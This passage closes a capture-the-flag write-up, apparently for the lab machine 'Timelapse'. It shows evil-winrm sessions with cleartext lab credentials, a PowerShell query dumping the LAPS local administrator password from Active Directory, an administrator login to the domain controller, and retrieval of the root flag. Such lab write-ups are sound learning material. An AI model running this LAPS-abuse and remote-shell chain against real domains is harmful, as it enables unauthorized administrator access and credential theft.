jbrown@Jabaris-MacBook-Pro evil-winrm % ./evil-winrm.rb -i 10.129.227.113 -u svc_deploy -p 'E3R$Q62^12p7PLlC%KWaxuaV' -P 5986 -S                          
/opt/homebrew/lib/ruby/gems/4.0.0/gems/winrm-2.3.9/lib/winrm/psrp/fragment.rb:35: warning: redefining 'object_id' may cause serious problems
/opt/homebrew/lib/ruby/gems/4.0.0/gems/winrm-2.3.9/lib/winrm/psrp/message_fragmenter.rb:29: warning: redefining 'object_id' may cause serious problems
                                        
Evil-WinRM shell v3.9
                                        
Warning: Remote path completions is disabled due to ruby limitation: undefined method 'quoting_detection_proc' for module Reline
                                        
Data: For more information, check Evil-WinRM GitHub: https://github.com/Hackplayers/evil-winrm#Remote-path-completion
                                        
Warning: SSL enabled
                                        
Info: Establishing connection to remote endpoint
/opt/homebrew/Cellar/ruby/4.0.1/lib/ruby/gems/4.0.0/gems/rexml-3.4.4/lib/rexml/xpath.rb:67: warning: REXML::XPath.each, REXML::XPath.first, REXML::XPath.match dropped support for nodeset...
*Evil-WinRM* PS C:\Users\svc_deploy\Documents>
```
Since `svc_deploy` is in **LAPS\_Readers**, we can now attempt to query Active Directory for the Domain Controller’s local Administrator password.

Because **Microsoft LAPS** stores the password in the `ms-Mcs-AdmPwd` attribute (in cleartext), if our permissions are correct, we should be able to read it directly.

From a PowerShell context as `svc_deploy`, we can query the computer object for the DC and request that attribute.

`Get-ADComputer -Filter * -Properties ms-Mcs-AdmPwd | Select-Object Name, ms-Mcs-AdmPwd````
*Evil-WinRM* PS C:\Users\svc_deploy\Desktop> Get-ADComputer -Filter * -Properties ms-Mcs-AdmPwd | Select-Object Name, ms-Mcs-AdmPwd
Name  ms-Mcs-AdmPwd
----  -------------
DC01  N7{.71GAz9-Q{N]&(j77!-Lf
DB01
WEB01
DEV01
*Evil-WinRM* PS C:\Users\svc_deploy\Desktop>
```
With the LAPS password pulled from the Domain Controller object, we now have the local Administrator credentials for `dc01`.

```
jbrown@Jabaris-MacBook-Pro evil-winrm % ./evil-winrm.rb -i 10.129.227.113 -u administrator  -p 'N7{.71GAz9-Q{N]&(j77!-Lf'  -S                  
'
'
/opt/homebrew/lib/ruby/gems/4.0.0/gems/winrm-2.3.9/lib/winrm/psrp/fragment.rb:35: warning: redefining 'object_id' may cause serious problems
/opt/homebrew/lib/ruby/gems/4.0.0/gems/winrm-2.3.9/lib/winrm/psrp/message_fragmenter.rb:29: warning: redefining 'object_id' may cause serious problems
                                        
Evil-WinRM shell v3.9
                                        
Warning: Remote path completions is disabled due to ruby limitation: undefined method 'quoting_detection_proc' for module Reline
                                        
Data: For more information, check Evil-WinRM GitHub: https://github.com/Hackplayers/evil-winrm#Remote-path-completion
                                        
Warning: SSL enabled
                                        
Info: Establishing connection to remote endpoint
*Evil-WinRM* PS C:\Users\Administrator\Documents> cd ../Desktop
*Evil-WinRM* PS C:\Users\Administrator\Desktop> dir
*Evil-WinRM* PS C:\Users\Administrator\Desktop> cd ..
*Evil-WinRM* PS C:\Users\Administrator> cd ..
*Evil-WinRM* PS C:\Users> dir
    Directory: C:\Users
Mode                LastWriteTime         Length Name
----                -------------         ------ ----
d-----       10/23/2021  11:27 AM                Administrator
d-----       10/25/2021   8:22 AM                legacyy
d-r---       10/23/2021  11:27 AM                Public
d-----       10/25/2021  12:23 PM                svc_deploy
d-----        2/23/2022   5:45 PM                TRX
*Evil-WinRM* PS C:\Users> cd TRX
*Evil-WinRM* PS C:\Users\TRX> dir
    Directory: C:\Users\TRX
Mode                LastWriteTime         Length Name
----                -------------         ------ ----
d-r---         3/3/2022  10:45 PM                3D Objects
d-r---         3/3/2022  10:45 PM                Contacts
d-r---         3/3/2022  10:45 PM                Desktop
d-r---         3/3/2022  10:45 PM                Documents
d-r---         3/3/2022  10:45 PM                Downloads
d-r---         3/3/2022  10:45 PM                Favorites
d-r---         3/3/2022  10:45 PM                Links
d-r---         3/3/2022  10:45 PM                Music
d-r---         3/3/2022  10:45 PM                Pictures
d-r---         3/3/2022  10:45 PM                Saved Games
d-r---         3/3/2022  10:45 PM                Searches
d-r---         3/3/2022  10:45 PM                Videos
*Evil-WinRM* PS C:\Users\TRX> cd Desktop
*Evil-WinRM* PS C:\Users\TRX\Desktop> dir
    Directory: C:\Users\TRX\Desktop
Mode                LastWriteTime         Length Name
----                -------------         ------ ----
-ar---        2/26/2026  12:29 PM             34 root.txt
*Evil-WinRM* PS C:\Users\TRX\Desktop> type root.txt
***FOUNDROOTFLAGEHERE*****
*Evil-WinRM* PS C:\Users\TRX\Desktop>
```
## Closing Thoughts

Timelapse wasn’t about flashy exploits or zero-days.

It was about process.

Every step came from structured enumeration:

- Read the services.
- Test assumptions.
- Pull the files.
- Crack what’s protected.
- Understand permissions.
- Abuse what’s misconfigured.

From anonymous SMB access, to cracking archives, to certificate authentication, to PowerShell history artifacts, to LAPS abuse — nothing here was accidental.

This box reinforced something important:

Active Directory compromise is rarely about “hacking harder.”

It’s about slowing down and understanding how enterprise environments are actually built.

We’re still on that CRTP learning train.

Still sharpening enumeration.

Still building discipline.

Timelapse was just another reminder — details win engagements.
